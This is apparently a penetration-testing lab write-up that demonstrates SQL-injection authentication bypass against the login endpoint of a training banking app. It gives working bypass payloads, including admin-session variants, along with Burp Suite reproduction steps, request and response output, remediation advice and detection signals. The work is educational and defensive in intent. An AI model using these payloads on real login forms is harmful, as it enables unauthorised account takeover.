# Day 02 — SQL Injection → Authentication Bypass

| Field | Value |
|---|---|
| Date | 2026-12-12 |
| Target | VulnBank — `https://vulnbank.org`, endpoint `POST /login` |
| Authorization | Sanctioned training app; tested against **my own** registered account |
| Tools | curl, Python 3 (`sqli_login.py`) |
| Time spent | ~2h |

## 1. Objective

Determine whether the login endpoint is vulnerable to SQL injection and, if so, demonstrate
an authentication bypass — **without** accessing any account that isn't mine.

## 2. Scope & ROE

`/login` accepts JSON `{"username","password"}`. To prove the vulnerability responsibly on a
shared host, I bypassed the password check **for my own test account** (`sj_test_5ae23c`)
rather than using an `OR 1=1`-style payload that would log me in as the first row in the
table (typically an admin). The admin-yielding variant is described but **was not executed**.

## 3. Methodology

I used a three-step control-probe-exploit approach ([`scripts/sqli_login.py`](./scripts/sqli_login.py)):

**Step 1 — Baseline (control).** My real username with a wrong password, to confirm normal rejection:
```json
POST /login  {"username":"sj_test_5ae23c","password":"definitely_wrong_pw"}
--> HTTP 401  {"message":"Invalid credentials","status":"error"}
```

**Step 2 — Probe.** A single quote in `username` to see if input breaks the query:
```json
POST /login  {"username":"sj_test_5ae23c'","password":"x"}
--> HTTP 500
{"error":"unterminated hexadecimal string literal at or near \"x'\"\n
  LINE 1: ...FROM users WHERE username='sj_test_5ae23c'' AND password='x'",
 "message":"Login failed","status":"error"}
```
The error **echoes the query**: `... FROM users WHERE username='<input>' AND password='<input>'`.
The username is concatenated directly into the SQL string — classic injection. The error also
confirms the backend is **PostgreSQL**.

**Step 3 — Exploit (auth bypass on my own account).** Close the username quote and comment out
the rest of the `WHERE` clause so the password check never runs:
```json
POST /login  {"username":"sj_test_5ae23c'-- -","password":"ignored"}
--> HTTP 200
{"message":"Login successful","accountNumber":"1962747082",
 "isAdmin":false,"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1...<redacted>"}
```
The resulting query becomes:
```sql
SELECT ... FROM users WHERE username='sj_test_5ae23c'-- -' AND password='ignored'
```
Everything after `--` is a comment, so the password condition is discarded. I received a
valid session token **with a password I know to be wrong** → authentication bypassed.

Script run:
```
1) baseline — correct username, wrong password
[baseline] HTTP 401 | Invalid credentials
2) probe — single quote to detect injection
[probe]    HTTP 500 | Login failed
3) bypass — comment out the password check (own account only)
[bypass]   HTTP 200 | Login successful
         -> token issued (auth bypassed): eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1...
RESULT: VULNERABLE — password check bypassed
```

## 4. Findings

### 4.1 SQL injection in `/login` → authentication bypass
- **Severity:** Critical — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` (9.8)
- **Class:** CWE-89 (SQL Injection) → CWE-287 (Improper Authentication) / OWASP A03:2021
- **Affected:** `POST /login`, parameter `username`

**Impact:** the `username` field is concatenated into the auth query. An attacker can log in
as **any user without a password**. Using my own account keeps this within ROE, but the same
class of payload — e.g. `admin'-- -` or `' OR is_admin=true LIMIT 1 -- -` — would grant an
**admin session**, i.e. full application compromise. The injection point is also usable for
UNION/error-based data extraction from the `users` table.

**Root cause:** string-concatenated SQL, e.g.
```python
cur.execute(f"SELECT ... FROM users WHERE username='{username}' AND password='{password}'")
```

**Remediation:**
- Use **parameterised queries / prepared statements** (`cur.execute(sql, (username, password))`) — never string formatting.
- Store passwords as salted hashes (bcrypt/argon2id) and verify in application code, so the
  password never appears in a SQL predicate at all.
- Return a generic `401` on failure; never surface DB errors (see 4.2).

### 4.2 Verbose SQL error disclosure
- **Severity:** Medium — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` (5.3)
- **Class:** CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Affected:** `POST /login` (and likely all endpoints while `FLASK_DEBUG=true`, per Day-01)

The 500 response returns the raw DB error **including the SQL statement**, which hands an
attacker the exact query shape and DBMS (PostgreSQL) — turning blind injection into trivial
error-based injection.

**Remediation:** catch exceptions, log server-side, return a generic error; disable debug in production.

## 5. Defender's View

| Signal | Detection |
|---|---|
| Injection attempts | WAF / log alert on SQL metacharacters (`'`, `--`, `/*`, `UNION`, `OR 1=1`) in `username`. |
| Error-based probing | Spike in `HTTP 500` from `/login` for one IP/session = active SQLi probing. |
| Auth bypass success | A `200` login immediately following `500`s from the same source; login succeeding with a username containing `--` or `'`. |
| Post-exploit | Parameterised queries make these payloads inert — the real fix doubles as the detection baseline. |

## 6. Script

[`scripts/sqli_login.py`](./scripts/sqli_login.py) — runs baseline → probe → bypass against a
username **you** supply. Deliberately avoids `OR 1=1` so it only ever touches your own account.
`python3 -I scripts/sqli_login.py --help`.

## 7. Reproduce in Burp Suite

1. **Capture the login.** Proxy your browser through Burp and submit the login
   form once. Find the `POST /login` request in **Proxy → HTTP history**.
2. **Send to Repeater** (right-click → *Send to Repeater*).
3. **Probe.** In the JSON body, set `"username":"sj_test_5ae23c'"` and *Send* →
   `HTTP 500` echoing `... WHERE username='...'' AND password='...'`. That echoed
   query is your injection confirmation (and tells you it's PostgreSQL).
4. **Bypass.** Change it to `"username":"sj_test_5ae23c'-- -"` with any password
   and *Send* → `HTTP 200` with a token. The `-- -` comments out the password
   check.

> ROE: use **your own** username only. The same payload shape (`admin'-- -`)
> would yield an admin session, but that's someone else's account — reserved for
> a local instance.

## 8. Lessons Learned

- An error message that echoes the query collapses the effort from "blind" to "trivial" — error
  verbosity is a force multiplier for the attacker.
- You can prove a critical finding **ethically**: bypassing auth into your *own* account
  demonstrates the flaw fully without ever accessing another user's data.
- Chained with Day-01's plaintext-password and `JWT_SECRET` leaks, this app has several
  independent paths to admin — a good reminder to report each finding by its own merit.

## References
- OWASP A03:2021 Injection · PortSwigger: SQL injection (authentication bypass)
- CWE-89, CWE-287, CWE-209
